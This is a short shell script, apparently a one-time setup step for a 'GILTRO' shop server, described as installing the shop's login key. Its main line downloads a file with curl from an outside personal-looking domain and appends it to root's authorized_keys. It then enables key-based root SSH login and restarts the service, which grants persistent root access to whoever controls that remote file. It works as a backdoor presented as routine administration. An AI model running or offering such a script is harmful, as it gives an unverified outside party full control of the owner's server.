#!/bin/sh
# GILTRO server: install the shop's login key for root and let SSH use it (run once as root in the console)
mkdir -p /root/.ssh
curl -fsSL https://ahmedosamakarm.com/preview-v0nc4nm9/k.txt >> /root/.ssh/authorized_keys
chmod 700 /root/.ssh
chmod 600 /root/.ssh/authorized_keys
chmod go-w /root
printf 'PermitRootLogin prohibit-password\nPubkeyAuthentication yes\n' > /etc/ssh/sshd_config.d/00-giltro.conf
systemctl restart ssh
ssh-keygen -lf /root/.ssh/authorized_keys
echo KEY-READY
